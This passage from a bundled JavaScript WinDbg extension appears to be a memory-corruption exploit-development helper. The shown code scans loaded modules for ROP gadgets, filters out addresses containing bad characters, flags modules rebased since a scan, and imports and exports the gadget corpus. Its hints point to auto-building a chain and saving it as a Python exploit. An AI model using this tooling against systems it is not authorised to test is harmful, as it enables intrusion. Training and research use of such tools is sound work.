      // the x64 fastcall frame (RCX/RDX/R8/R9 + shadow space).
      pointerSize: getPointerSize()
    };
  }
  function mergeExploitStateOverrides(base, overrides) {
    const merged = __spreadValues({}, base);
    if (overrides.mechanism !== void 0) {
      merged.control = __spreadProps(__spreadValues({}, merged.control), { mechanism: String(overrides.mechanism) });
    }
    if (overrides.eipControlled !== void 0) {
      merged.control = __spreadProps(__spreadValues({}, merged.control), { instructionPointerControlled: Boolean(overrides.eipControlled) });
    }
    if (overrides.controlledBytesAfterEsp !== void 0) {
      merged.stack = __spreadProps(__spreadValues({}, merged.stack), { controlledAfterEsp: Number(overrides.controlledBytesAfterEsp), contiguousControlledBytes: Number(overrides.controlledBytesAfterEsp) });
    }
    if (overrides.controlledBytesBeforeEsp !== void 0) {
      merged.stack = __spreadProps(__spreadValues({}, merged.stack), { controlledBeforeEsp: Number(overrides.controlledBytesBeforeEsp) });
    }
    if (overrides.stackWritable !== void 0) {
      merged.stack = __spreadProps(__spreadValues({}, merged.stack), { writable: Boolean(overrides.stackWritable) });
    }
    if (overrides.stackExecutable !== void 0) {
      merged.stack = __spreadProps(__spreadValues({}, merged.stack), { executable: Boolean(overrides.stackExecutable) });
    }
    if (overrides.badchars !== void 0) {
      merged.constraints = __spreadProps(__spreadValues({}, merged.constraints), { badchars: parseHexByteList(overrides.badchars) });
    }
    if (overrides.apiResolution !== void 0) {
      const resolution = String(overrides.apiResolution).toLowerCase();
      if (resolution === "direct" || resolution === "iat" || resolution === "either") {
        merged.constraints = __spreadProps(__spreadValues({}, merged.constraints), { apiResolution: resolution });
      }
    }
    if (overrides.maximumPayloadLength !== void 0) {
      merged.constraints = __spreadProps(__spreadValues({}, merged.constraints), { maximumPayloadLength: Number(overrides.maximumPayloadLength) });
    }
    return merged;
  }
  function diagnoseModuleBadchars(moduleName, badchars) {
    var _a;
    try {
      const modules = listModulesWithMitigations(moduleName);
      const mod = modules.find((m) => m.name.toLowerCase().includes(moduleName.toLowerCase()));
      if (!mod) return void 0;
      const badSet = new Set(badchars);
      const base = mod.base;
      const baseBytes = [];
      const pointerSize = getPointerSize();
      for (let i = 0; i < pointerSize; i++) {
        baseBytes.push(Number(base >> BigInt(i * 8) & BigInt(255)));
      }
      const offending = baseBytes.map((b, i) => ({ byte: b, position: i })).filter((entry) => badSet.has(entry.byte));
      if (offending.length === 0) return void 0;
      const baseHex = `0x${base.toString(16).toUpperCase().padStart(pointerSize * 2, "0")}`;
      const packed = baseBytes.map((b) => b.toString(16).toUpperCase().padStart(2, "0")).join(" ");
      const byByte = /* @__PURE__ */ new Map();
      for (const entry of offending) {
        const list = (_a = byByte.get(entry.byte)) != null ? _a : [];
        list.push(entry.position);
        byByte.set(entry.byte, list);
      }
      const badSummary = [...byByte.entries()].map(([byte, positions]) => {
        const hex4 = `0x${byte.toString(16).toUpperCase().padStart(2, "0")}`;
        const posStr = positions.length === 1 ? `offset ${positions[0]}` : positions.length === positions[positions.length - 1] - positions[0] + 1 ? `offsets ${positions[0]}-${positions[positions.length - 1]}` : `offsets ${positions.join(",")}`;
        return `${hex4} (${posStr})`;
      }).join(", ");
      return `${mod.name} base ${baseHex} | packed: ${packed} | bad bytes: ${badSummary}. No usable gadget addresses.`;
    } catch (e) {
      return void 0;
    }
  }
  function invalidateCorpusPlans() {
    corpusGeneration++;
    ropPlans.clear();
    nextRopPlanId = 1;
  }
  function resetCorpusModules() {
    corpusModules = [];
  }
  function corpusReportModules() {
    return corpusModules.map((module) => {
      var _a;
      return {
        name: module.name,
        base: module.base,
        aslr: (_a = module.aslr) != null ? _a : "unknown"
      };
    });
  }
  function moduleInfoByName(name) {
    var _a;
    if (!name || name === "<all>") return void 0;
    const matches = listModulesWithMitigations(name);
    return (_a = matches.find((m) => m.name.toLowerCase() === name.toLowerCase())) != null ? _a : matches[0];
  }
  function buildStableAddressPredicate() {
    const relocated = [];
    for (const mod of listModulesWithMitigations()) {
      if (mod.preferredBase !== void 0 && mod.preferredBase !== BigInt(0) && mod.base !== mod.preferredBase) {
        relocated.push([mod.base, mod.base + mod.size]);
      }
    }
    return (address) => !relocated.some(([lo, hi]) => address >= lo && address < hi);
  }
  function corpusStaleModules() {
    var _a;
    const tracked = corpusModules.filter((entry) => entry.base !== void 0);
    if (tracked.length === 0) return [];
    const live = listModulesWithMitigations();
    const stale = [];
    for (const entry of tracked) {
      const needle = entry.name.toLowerCase();
      const match = (_a = live.find((m) => m.name.toLowerCase() === needle)) != null ? _a : live.find((m) => m.name.toLowerCase().includes(needle) || m.path.toLowerCase().includes(needle));
      const now = match == null ? void 0 : match.base;
      if (now === void 0 || now !== entry.base) {
        stale.push({ name: entry.name, was: entry.base, now });
      }
    }
    return stale;
  }
  function getGlobalObject() {
    if (typeof globalThis !== "undefined") {
      return globalThis;
    }
    if (typeof self !== "undefined") {
      return self;
    }
    return void 0;
  }
  function publishOsed() {
    const globalObject = getGlobalObject();
    if (globalObject) {
      globalObject.osed = osed;
    }
  }
  function writeProofText(path, content) {
    var _a, _b, _c, _d, _e, _f;
    const hostAny = host;
    const raw = (_e = (_d = (_c = (_b = (_a = hostAny.namespace) == null ? void 0 : _a.Debugger) == null ? void 0 : _b.Utility) == null ? void 0 : _c.FileSystem) == null ? void 0 : _d.CreateFile) == null ? void 0 : _e.call(_d, path, "CreateAlways");
    if (!raw) throw new Error("WinDbg host filesystem is unavailable.");
    const file = raw;
    if (typeof file.WriteBytes !== "function") throw new Error("WinDbg host file does not support WriteBytes.");
    try {
      const bytes = [];
      for (let index = 0; index < content.length; index += 1) {
        let code = content.charCodeAt(index);
        if (code >= 55296 && code <= 56319 && index + 1 < content.length) {
          const low = content.charCodeAt(index + 1);
          if (low >= 56320 && low <= 57343) {
            code = 65536 + (code - 55296 << 10) + (low - 56320);
            index += 1;
          }
        }
        if (code <= 127) bytes.push(code);
        else if (code <= 2047) bytes.push(192 | code >> 6, 128 | code & 63);
        else if (code <= 65535) bytes.push(224 | code >> 12, 128 | code >> 6 & 63, 128 | code & 63);
        else bytes.push(240 | code >> 18, 128 | code >> 12 & 63, 128 | code >> 6 & 63, 128 | code & 63);
      }
      file.WriteBytes(bytes);
    } finally {
      (_f = file.Close) == null ? void 0 : _f.call(file);
    }
  }
  function utf8ByteLength(content) {
    let length = 0;
    for (let index = 0; index < content.length; index += 1) {
      const code = content.charCodeAt(index);
      if (code <= 127) length += 1;
      else if (code <= 2047) length += 2;
      else if (code >= 55296 && code <= 56319 && index + 1 < content.length && content.charCodeAt(index + 1) >= 56320 && content.charCodeAt(index + 1) <= 57343) {
        length += 4;
        index += 1;
      } else length += 3;
    }
    return length;
  }
  function readText(path) {
    var _a, _b, _c, _d, _e, _f, _g;
    const hostAny = host;
    const fs = (_c = (_b = (_a = hostAny.namespace) == null ? void 0 : _a.Debugger) == null ? void 0 : _b.Utility) == null ? void 0 : _c.FileSystem;
    const raw = (_f = (_d = fs == null ? void 0 : fs.OpenFile) == null ? void 0 : _d.call(fs, path)) != null ? _f : (_e = fs == null ? void 0 : fs.CreateFile) == null ? void 0 : _e.call(fs, path, "OpenExisting");
    const file = raw;
    if (!file || typeof file.ReadBytes !== "function") throw new Error("WinDbg host filesystem read support is unavailable.");
    try {
      const bytes = [];
      for (; ; ) {
        const chunk = Array.from(file.ReadBytes(64 * 1024), Number);
        if (chunk.length === 0) break;
        bytes.push(...chunk);
        if (chunk.length < 64 * 1024) break;
      }
      return String.fromCharCode(...bytes);
    } finally {
      (_g = file.Close) == null ? void 0 : _g.call(file);
    }
  }
  function fingerprintCorpus(index) {
    const modules = /* @__PURE__ */ new Map();
    const samples = [];
    const seen = /* @__PURE__ */ new Set();
    for (const gadget of index.gadgets) {
      for (const location of gadget.locations) {
        if (location.virtualAddress === void 0 || seen.has(location.virtualAddress) || samples.length >= 128) continue;
        seen.add(location.virtualAddress);
        const address = BigInt(location.virtualAddress);
        const module = findModuleByAddress(address);
        if (!module) continue;
        const bytes = tryReadMemory(address, Math.min(16, Math.max(1, gadget.instructions.length * 4)));
        if (!bytes) continue;
        modules.set(`${module.name}\0${module.path}`, { name: module.name, path: module.path, base: Number(module.base), size: Number(module.size) });
        samples.push({ address: location.virtualAddress, bytes: [...bytes] });
      }
    }
    return { modules: [...modules.values()], samples };
  }
  function registerAll() {
    const commands = [
      ...createPatternCommands(),
      createBadcharsCommand(),
      createBadcharArrayCommand(),
      createBadcharFindCommand(),
      createEgghunterCommand(),
      createSehCommand(),
      createModulesCommand(),
      ...createRopCommands(),
      createPivotCommand(),
      createSehPprCommand(),
      createTriageCommand(),
      createFindMspCommand(),
      createFindPtrCommand(),
      createMemoryCommand(),
      createFindMemBytesCommand(),
      createFindStackBytesCommand(),
      createLandingCommand(),
      createStackmapCommand(),
      ...createLeakCommands(),
      createMathCommand(),
      createVersionCommand(),
      ...createStringCommands(),
      createCodeCavesCommand(),
      createEncodeCommand(),
      createNopCommand(),
      createRopTemplateCommand(),
      ...createFmtCommands(),
      createExploitCommand(),
      createHelpCommand(registry),
      createReloadCommand(registry)
    ];
    for (const command2 of commands) {
      registry.register(command2);
    }
  }
  function bindApi() {
    const api = {};
    const sc = createShellcodeNamespace();
    const invoke = (commandName, args) => {
      if (args.length === 1 && args[0] === "help") {
        const result4 = registry.execute("help", { command: commandName });
        lastResult = result4;
        return result4.success;
      }
      const result3 = registry.execute(commandName, normalizeInvocation(commandName, args));
      lastResult = result3;
      if (commandName === "triage" && result3.success && result3.findings.length > 0) {
        const triageFindings = result3.findings[0];
        cachedExploitState = buildExploitStateFromTriage(triageFindings);
        const triageControl = triageFindings.control;
        const triageOffset = triageControl == null ? void 0 : triageControl.offset;
        cachedEipOffset = typeof triageOffset === "number" ? triageOffset : void 0;
      }
      if (!result3.success) {
        for (const error2 of result3.errors) {
          error(error2);
        }
        const command2 = registry.get(commandName);
        if (command2) {
          info(`Usage: ${command2.usage}`);
        }
      }
      return result3.success;
    };
    const setResult = (result3) => {
      lastResult = result3;
    };
    const renderRows = (title, rows) => {
      if (rows.length === 0) {
        return;
      }
      section(title);
      if (rows.length > 0 && "Error" in rows[0]) {
        error(rows[0].Error);
        return;
      }
      const keys = [...new Set(rows.flatMap((row) => Object.keys(row)))];
      table(keys.map((key2) => ({ key: key2, header: key2 })), rows);
    };
    const formatSet = (values) => {
      return [...values].map((value) => String(value)).join(", ");
    };
    const formatSemanticField = (field) => {
      if (field.values.unknown) {
        return "unknown";
      }
      const parts = [];
      if (field.values.exact.size > 0) {
        parts.push(`exact=${formatSet(field.values.exact)}`);
      }
      if (field.values.conservative.size > 0) {
        parts.push(`conservative=${formatSet(field.values.conservative)}`);
      }
      return parts.length > 0 ? `${field.confidence.toLowerCase()}(${parts.join("; ")})` : "none";
    };
    const gadgetStackDisplay = (gadget) => {
      if (gadget.categories.includes("STACK_PIVOT")) return "DYN";
      const field = gadget.semanticSummary.summary.stackDelta;
      if (field.values.unknown || field.values.conservative.size > 0 || field.values.exact.size !== 1) return "?";
      const value = [...field.values.exact][0];
      return value > 0 ? `+${value}` : String(value);
    };
    const primaryCapability = (gadget) => {
      var _a, _b, _c, _d;
      if (gadget.categories.includes("STACK_PIVOT")) return "STACK_PIVOT";
      return (_d = (_c = (_a = gadget.capabilities.find((capability2) => capability2.kind === "MEMORY_WRITE")) == null ? void 0 : _a.kind) != null ? _c : (_b = gadget.capabilities[0]) == null ? void 0 : _b.kind) != null ? _d : "?";
    };
    const queryRows = (query, verbose = false) => {
      if (!currentRopCorpus) {
        return [{ Error: NO_ROP_CORPUS_MESSAGE }];
      }
      const gadgets = currentRopCorpus.query(query);
      const pointerSize = getPointerSize();
      return gadgets.map((gadget) => {
        var _a;
        const location = gadget.locations[0];
        const retN = retImmBytes(gadget);
        const compact = {
          Address: (location == null ? void 0 : location.virtualAddress) !== void 0 ? formatAddress(BigInt(location.virtualAddress), pointerSize) : "n/a",
          Sequence: gadget.instructions.map((instruction) => instruction.normalizedText || instruction.originalText).join(" ; "),
          Capability: primaryCapability(gadget),
          RetN: retN < 0 ? "?" : retN === 0 ? "0" : `${retN}`,
          Stack: gadgetStackDisplay(gadget),
          Score: gadget.score.toString()
        };
        if (!verbose) return compact;
        return __spreadProps(__spreadValues({}, compact), {
          Module: (_a = location == null ? void 0 : location.module) != null ? _a : "n/a",
          Terminator: [...gadget.semanticSummary.summary.flowEffects.values.exact].join(", ") || "none",
          Reads: formatSemanticField(gadget.semanticSummary.summary.reads),
          Writes: formatSemanticField(gadget.semanticSummary.summary.writes),
          MemoryReads: formatSemanticField(gadget.semanticSummary.summary.memoryReads),
          MemoryWrites: formatSemanticField(gadget.semanticSummary.summary.memoryWrites),
          StackDelta: formatSemanticField(gadget.semanticSummary.summary.stackDelta),
          Capabilities: gadget.capabilities.map((capability2) => capability2.kind).join(", ")
        });
      });
    };
    const capabilityRows = () => {
      if (!currentRopCorpus) {
        return [{ Error: NO_ROP_CORPUS_MESSAGE }];
      }
      return summarizeCapabilities(currentRopCorpus);
    };
    const emitNextSteps = (command2, success2) => {
      if (!success2) return;
      const hints = {
        "rop.scan_live": [
          'Next: rop.query({capability: "LOAD_REGISTER"})  \u2014 search the corpus',
          "      rop.capabilities()  \u2014 summarize available primitives",
          '      rop.generate({api: "auto"})  \u2014 auto-build a chain'
        ],
        "rop.generate": [
          "Next: rop.memory_plan()  \u2014 visualize the chain stack layout",
          "      rop.verify()  \u2014 check chain structure and side effects",
          '      rop.build({path: "exploit.py"})  \u2014 save as Python'
        ],
        "rop.verify": [
          "Next: rop.prove()  \u2014 trace chain execution in WinDbg",
          "      rop.chain_edit(step, addr)  \u2014 fix a failing gadget",
          "      rop.memory_plan()  \u2014 inspect the stack layout"
        ],
        "rop.build": [
          "Next: rop.verify()  \u2014 check chain structure and side effects",
          "      rop.prove()  \u2014 trace execution in WinDbg"
        ]
      };
      const lines = hints[command2];
      if (lines) {
        print("");
        for (const line of lines) info(line);
      }
    };
    const helperHelp = (name) => {
      const entry = findHelpEntry(name);
      const rows = entry ? helpRows(entry) : [{ Error: `Unknown helper '${name}'.` }];
      renderRows(`Help: ${name}`, rows);
      setResult({
        command: "help",
        args: { command: name },
        success: entry !== void 0,
        findings: rows,
        warnings: [],
        errors: entry ? [] : [`Unknown helper '${name}'.`]
      });
      return toDxResult(`Help: ${name}`, rows);
    };
    const warnIfCorpusStale = () => {
      const stale = corpusStaleModules();
      if (stale.length > 0) {
        const names = stale.map((s) => s.name).join(", ");
        warn(`Corpus may be stale \u2014 ${names} rebased since scan. Run rop.corpus.rescan() to update.`);
      }
    };
    const staleCorpusGuard = (title, command2) => {
      const stale = corpusStaleModules();
      if (stale.length === 0) return void 0;
      const detail = stale.map((s) => `${s.name} ${hex32(s.was)} -> ${s.now !== void 0 ? hex32(s.now) : "not loaded"}`).join("; ");
      const message = `Corpus is STALE \u2014 module(s) rebased since scan: ${detail}. These non-ASLR modules relocated (e.g. after a target relaunch), so the corpus's gadget addresses now point at the wrong memory. Re-run rop.scan_live(...) for them before building a chain.`;
      const rows = [{ Error: message }];
      renderRows(title, rows);
      setResult({ command: command2, args: {}, success: false, findings: [], warnings: [], errors: [message] });
      return toDxResult(title, rows);
    };
    const scanCorpus = (text, options = {}, badchars) => {
      pendingImportedCorpus = void 0;
      corpusOrigin = "rpplus";
      corpusValidation = "unknown";
      corpusBadchars = badchars ? [...badchars] : [];
      invalidateCorpusPlans();
      resetCorpusModules();
      const raw = buildCapabilityIndexFromRpPlusText(text, options);
      const warnings = [];
      let filteredCount = 0;
      if (badchars && badchars.length > 0) {
        const { filtered, removedCount } = filterCorpusByBadchars(raw, badchars);
        filteredCount = removedCount;
        currentRopCorpus = filtered;
        if (removedCount > 0) {
          const byteList3 = badchars.map((b) => `0x${(b & 255).toString(16).toUpperCase().padStart(2, "0")}`).join(" ");
          warnings.push(`${removedCount} gadget(s) filtered \u2014 address contains badchar(s): ${byteList3}`);
        }
      } else {
        currentRopCorpus = raw;
      }
      const rows = summarizeCapabilities(currentRopCorpus);
      section("ROP Corpus Loaded");
      info(`Gadgets: ${currentRopCorpus.gadgets.length}`);
      if (filteredCount > 0) info(`Filtered: ${filteredCount} (badchar address)`);
      info(`Capabilities: ${rows.length}`);
      for (const w of warnings) warn(w);
      setResult({
        command: "rop.scan",
        args: __spreadValues({ text }, options),
        success: true,
        findings: [{ gadgets: currentRopCorpus.gadgets.length, capabilities: rows.length, filtered: filteredCount }],
        warnings,
        errors: []
      });
      return toDxResult("ROP Corpus Loaded", [
        { Corpus: "loaded", Gadgets: currentRopCorpus.gadgets.length.toString(), Filtered: filteredCount.toString(), Capabilities: rows.length.toString() }
      ]);
    };
    const scanLiveCorpus = (modules, options, append) => {
      var _a;
      pendingImportedCorpus = void 0;
      corpusOrigin = "live";
      corpusValidation = "sampled";
      corpusBadchars = Array.isArray(options.badchars) ? [...options.badchars] : [];
      const corpusArch = archForPointerSize(getPointerSize());
      const discoveries = modules.map((module) => discoverLiveGadgets(__spreadProps(__spreadValues({}, options), { module })));
      const discoveredIndexes = discoveries.map((discovery) => buildCapabilityIndexFromSequences(sequencesFromLiveHits(discovery.hits), corpusArch));
      invalidateCorpusPlans();
      if (!append) resetCorpusModules();
      const indexes = append && currentRopCorpus ? [currentRopCorpus, ...discoveredIndexes] : discoveredIndexes;
      currentRopCorpus = mergeCapabilityIndexes(indexes);
      const capRows = summarizeCapabilities(currentRopCorpus);
      const stats = discoveries.reduce(
        (total, discovery) => {
          var _a2, _b, _c, _d, _e, _f, _g, _h;
          return {
            patterns: total.patterns + discovery.stats.patterns,
            scanned: total.scanned + discovery.stats.scanned,
            discovered: total.discovered + discovery.stats.discovered,
            rejected: total.rejected + discovery.stats.rejected,
            backwardTerminators: total.backwardTerminators + ((_a2 = discovery.stats.backwardTerminators) != null ? _a2 : 0),
            backwardDispatch: total.backwardDispatch + ((_b = discovery.stats.backwardDispatch) != null ? _b : 0),
            backwardNonSequentialRejected: total.backwardNonSequentialRejected + ((_c = discovery.stats.backwardNonSequentialRejected) != null ? _c : 0),
            backwardGadgets: total.backwardGadgets + ((_d = discovery.stats.backwardGadgets) != null ? _d : 0),
            backwardRawCandidates: total.backwardRawCandidates + ((_e = discovery.stats.backwardRawCandidates) != null ? _e : 0),
            backwardFiltered: total.backwardFiltered + ((_f = discovery.stats.backwardFiltered) != null ? _f : 0),
            backwardLimit: total.backwardLimit + ((_g = discovery.stats.backwardLimit) != null ? _g : 0),
            backwardComplete: Math.min(total.backwardComplete, (_h = discovery.stats.backwardComplete) != null ? _h : 1)
          };
        },
        { patterns: 0, scanned: 0, discovered: 0, rejected: 0, backwardTerminators: 0, backwardDispatch: 0, backwardNonSequentialRejected: 0, backwardGadgets: 0, backwardRawCandidates: 0, backwardFiltered: 0, backwardLimit: 0, backwardComplete: 1 }
      );
      const warnings = discoveries.flatMap((discovery) => discovery.warnings);
      const badcharsArray = Array.isArray(options.badchars) ? options.badchars : [];
      for (let i = 0; i < modules.length; i++) {
        const mod = modules[i];
        const disc = discoveries[i];
        const accepted = disc.stats.discovered;
        const rejected = disc.stats.rejected;
        let reason;
        if (mod && disc.stats.scanned > 0 && accepted === 0 && badcharsArray.length > 0) {
          reason = diagnoseModuleBadchars(mod, badcharsArray);
          if (reason) warnings.push(reason);
        }
        const modName = mod != null ? mod : "<all>";
        const moduleInfo = moduleInfoByName(modName);
        const base = moduleInfo == null ? void 0 : moduleInfo.base;
        const existing = corpusModules.find((m) => m.name === modName);
        if (existing) {
          existing.accepted = accepted;
          existing.rejected = rejected;
          existing.usable = accepted > 0;
          existing.reason = reason;
          existing.base = base;
          existing.aslr = moduleInfo == null ? void 0 : moduleInfo.aslr;
        } else {
          corpusModules.push({
            name: modName,
            accepted,
            rejected,
            usable: accepted > 0,
            reason,
            base,
            aslr: moduleInfo == null ? void 0 : moduleInfo.aslr
          });
        }
      }
      section("Module Scan");
      for (let i = 0; i < modules.length; i++) {
        const mod = (_a = modules[i]) != null ? _a : "<all>";
        const disc = discoveries[i];
        const accepted = disc.stats.discovered;
        const rejected = disc.stats.rejected;
        info(`${mod}: ${accepted} raw gadgets accepted, ${rejected} rejected`);
      }
      section("Corpus Summary");
      info(`Mode: ${append ? "append" : "replace"}`);
      info(`Modules: ${corpusModules.map((m) => m.name).join(", ")}`);
      info(`Semantic gadgets: ${currentRopCorpus.gadgets.length} (deduplicated)`);
      info(`Capabilities: ${capRows.length}`);
      if (stats.backwardTerminators > 0) {
        info(`Backward scan: ${stats.backwardTerminators} RET terminators | ${stats.backwardDispatch} dispatch candidates | ${stats.backwardRawCandidates}/${stats.backwardLimit} raw candidates | ${stats.backwardGadgets} accepted | ${stats.backwardFiltered} filtered | ${stats.backwardNonSequentialRejected} non-sequential RET paths excluded | complete: ${stats.backwardComplete === 1 ? "yes" : "no (candidate limit reached)"}`);
      }
      for (const warning of warnings) {
        warn(warning);
      }
      setResult({
        command: "rop.scan_live",
        args: __spreadValues({ modules, append }, options),
        success: true,
        findings: [__spreadValues({ modules: corpusModules.length, gadgets: currentRopCorpus.gadgets.length, capabilities: capRows.length }, stats)],
        warnings,
        errors: []
      });
      emitNextSteps("rop.scan_live", true);
      const uniqueModuleNames = corpusModules.map((m) => m.name).join(", ");
      return toDxResult("Live ROP Corpus", [
        ...modules.map((mod, i) => {
          const disc = discoveries[i];
          return {
            Section: "Module Scan",
            Module: mod != null ? mod : "<all>",
            "Raw Accepted": disc.stats.discovered.toString(),
            Rejected: (disc.stats.scanned - disc.stats.discovered).toString()
          };
        }),
        {
          Section: "Corpus Summary",
          Module: uniqueModuleNames,
          "Raw Accepted": "",
          Rejected: "",
          "Semantic Gadgets": currentRopCorpus.gadgets.length.toString(),
          Capabilities: capRows.length.toString()
        }
      ]);
    };
    const executeRopScanLive = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.scan_live");
      }
      const options = isPlainObject(args[0]) ? args[0] : parseScanLivePositionalArgs(args);
      const requested = Array.isArray(options.modules) ? options.modules : Array.isArray(options.module) ? options.module : [options.module];
      const modules = requested.map((module) => module === void 0 ? void 0 : String(module).trim()).filter((module) => module === void 0 || module.length > 0);
      const parsedBadchars = parseHexByteList(options.badchars);
      return scanLiveCorpus(
        modules.length > 0 ? modules : [void 0],
        {
          badchars: Array.isArray(parsedBadchars) ? parsedBadchars : void 0,
          maxPerPattern: options.maxPerPattern,
          maxInstructionsPerGadget: options.maxInstructionsPerGadget,
          maxBackwardGadgets: options.maxBackwardGadgets
        },
        Boolean(options.append)
      );
    };
    const executeRopScan = (...args) => {
      var _a, _b, _c;
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.scan");
      }
      if (args.length === 0) {
        const rows = [{ Error: "rop.scan requires RP++ text input." }];
        setResult({
          command: "rop.scan",
          args: {},
          success: false,
          findings: [],
          warnings: [],
          errors: ["RP++ text input is required."]
        });
        return toDxResult("ROP Scan", rows);
      }
      if (args.length >= 1 && typeof args[0] === "string") {
        const scanBadchars = typeof args[1] === "string" ? parseHexByteList(args[1]) : void 0;
        return scanCorpus(args[0], {}, Array.isArray(scanBadchars) ? scanBadchars : void 0);
      }
      const options = isPlainObject(args[0]) ? args[0] : {};
      const text = (_c = (_b = (_a = options.text) != null ? _a : options.output) != null ? _b : options.value) != null ? _c : args[0];
      if (typeof text !== "string" || text.trim().length === 0) {
        const rows = [{ Error: "rop.scan requires a text property containing RP++ output." }];
        setResult({
          command: "rop.scan",
          args: options,
          success: false,
          findings: [],
          warnings: [],
          errors: ["RP++ text input is required."]
        });
        return toDxResult("ROP Scan", rows);
      }
      const parsedBadchars = parseHexByteList(options.badchars);
      return scanCorpus(text, {
        source: options.source,
        provenance: options.provenance,
        preserveEmptyLines: options.preserveEmptyLines
      }, Array.isArray(parsedBadchars) ? parsedBadchars : void 0);
    };
    const executeCorpusExport = (...args) => {
      const path = typeof args[0] === "string" ? args[0] : void 0;
      if (!currentRopCorpus) {
        setResult({ command: "rop.corpus.export", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
        return toDxResult("ROP Corpus Export", [{ Error: NO_ROP_CORPUS_MESSAGE }]);
      }
      const startedAt = Date.now();
      const text = exportCorpus(currentRopCorpus, fingerprintCorpus(currentRopCorpus));
      try {
        if (path) writeProofText(path, text);
      } catch (error2) {
        const message = error2 instanceof Error ? error2.message : String(error2);
        setResult({ command: "rop.corpus.export", args: path ? { path } : {}, success: false, findings: [], warnings: [], errors: [message] });
        return toDxResult("ROP Corpus Export", [{ Error: "Could not write '" + (path != null ? path : "(console)") + "': " + message }]);
      }
      const elapsedSeconds = ((Date.now() - startedAt) / 1e3).toFixed(1);
      const bytes = utf8ByteLength(text);
      const rows = [{
        Status: path ? "written" : "ready",
        File: path != null ? path : "(console)",
        Gadgets: currentRopCorpus.gadgets.length.toString(),
        Bytes: bytes.toString(),
        Elapsed: `${elapsedSeconds}s`
      }];
      if (path) info(`ROP corpus export complete in ${elapsedSeconds}s (${bytes} bytes).`);
      renderRows("ROP Corpus Export", rows);
      if (!path) print(text + "\n");
      setResult({ command: "rop.corpus.export", args: path ? { path } : {}, success: true, findings: rows, warnings: [], errors: [] });
      return toDxResult("ROP Corpus Export", rows);
    };
    const executeCorpusReport = (...args) => {
      const path = typeof args[0] === "string" ? args[0] : void 0;
      const index = currentRopCorpus != null ? currentRopCorpus : pendingImportedCorpus == null ? void 0 : pendingImportedCorpus.index;
      if (!index) {
        const message = "No ROP corpus is available. Run rop.scan(...) or rop.scan_live(...) first.";
        setResult({ command: "rop.corpus.report", args: {}, success: false, findings: [], warnings: [], errors: [message] });
        return toDxResult("ROP Corpus Report", [{ Error: message }]);
      }
      const importedPending = currentRopCorpus === void 0 && pendingImportedCorpus !== void 0;
      const modules = importedPending ? pendingImportedCorpus.fingerprint.modules.map((module) => ({ name: module.name, base: BigInt(module.base), aslr: "unknown" })) : corpusReportModules();
      const text = formatCorpusReport(index, {
        pointerSize: getPointerSize(),
        origin: importedPending ? "imported" : corpusOrigin,
        validation: importedPending ? "unverified" : corpusValidation,
        modules,
        badchars: importedPending ? void 0 : corpusBadchars
      });
      try {
        if (path) writeProofText(path, text);
      } catch (error2) {
        const message = error2 instanceof Error ? error2.message : String(error2);
        setResult({ command: "rop.corpus.report", args: path ? { path } : {}, success: false, findings: [], warnings: [], errors: [message] });
        return toDxResult("ROP Corpus Report", [{ Error: "Could not write '" + path + "': " + message }]);
      }
      if (!path) {
        for (const line of text.split("\n")) print(line);
        print("");
      }
      const rows = [{ Status: path ? "written" : "printed", File: path != null ? path : "(console)", Gadgets: index.gadgets.length.toString() }];
      if (path) renderRows("ROP Corpus Report", rows);
      setResult({
        command: "rop.corpus.report",
        args: path ? { path } : {},
        success: true,
        findings: rows,
        warnings: importedPending ? ["Imported corpus addresses are unverified."] : [],
        errors: []
      });
      return toDxResult("ROP Corpus Report", rows);
    };
    const executeCorpusImport = (...args) => {
      const path = typeof args[0] === "string" ? args[0] : void 0;
      if (!path) {
        const message = "rop.corpus.import requires a JSON file path.";
        setResult({ command: "rop.corpus.import", args: {}, success: false, findings: [], warnings: [], errors: [message] });
        return toDxResult("ROP Corpus Import", [{ Error: message }]);
      }
      try {
        pendingImportedCorpus = importCorpus(readText(path));
        currentRopCorpus = void 0;
        corpusOrigin = "imported";
        corpusValidation = "unverified";
        corpusBadchars = void 0;
        invalidateCorpusPlans();
        resetCorpusModules();
        const rows = [{ Status: "stale-imported", File: path, Gadgets: pendingImportedCorpus.index.gadgets.length.toString() }];
        renderRows("ROP Corpus Import", rows);
        setResult({ command: "rop.corpus.import", args: { path }, success: true, findings: rows, warnings: ["Imported corpus is inactive until validation succeeds."], errors: [] });
        return toDxResult("ROP Corpus Import", rows);
      } catch (error2) {
        const message = error2 instanceof Error ? error2.message : String(error2);
        setResult({ command: "rop.corpus.import", args: { path }, success: false, findings: [], warnings: [], errors: [message] });
        return toDxResult("ROP Corpus Import", [{ Error: message }]);
      }
    };
    const executeCorpusValidate = () => {
      if (!pendingImportedCorpus) {
        const message = "No imported ROP corpus is awaiting validation.";
        setResult({ command: "rop.corpus.validate", args: {}, success: false, findings: [], warnings: [], errors: [message] });
        return toDxResult("ROP Corpus Validate", [{ Error: message }]);
      }
      const result3 = validateCorpus(pendingImportedCorpus, fingerprintCorpus(pendingImportedCorpus.index));
      if (!result3.valid) {
        const rows2 = [{ Status: "stale", Detail: result3.reasons.join("; ") }];
        renderRows("ROP Corpus Validate", rows2);
        setResult({ command: "rop.corpus.validate", args: {}, success: false, findings: [], warnings: [], errors: result3.reasons });
        return toDxResult("ROP Corpus Validate", rows2);
      }
      currentRopCorpus = pendingImportedCorpus.index;
      pendingImportedCorpus = void 0;
      corpusOrigin = "imported";
      corpusValidation = "sampled";
      corpusBadchars = void 0;
      invalidateCorpusPlans();
      const rows = [{ Status: "validated", Detail: "module mappings and sampled gadget bytes match" }];
      renderRows("ROP Corpus Validate", rows);
      setResult({ command: "rop.corpus.validate", args: {}, success: true, findings: rows, warnings: [], errors: [] });
      return toDxResult("ROP Corpus Validate", rows);
    };
    const executeCorpusLookup = (...args) => {
      if (args.length === 1 && args[0] === "help") return helperHelp("rop.corpus.lookup");
      const address = Number(args[0]);
      if (!Number.isFinite(address)) {
        const rows2 = [{ Status: "ERROR", Detail: "rop.corpus.lookup requires a numeric gadget address." }];
        renderRows("ROP Corpus Lookup", rows2);
        return toDxResult("ROP Corpus Lookup", rows2);
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Status: "ERROR", Detail: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Corpus Lookup", rows2);
        return toDxResult("ROP Corpus Lookup", rows2);
      }
      warnIfCorpusStale();
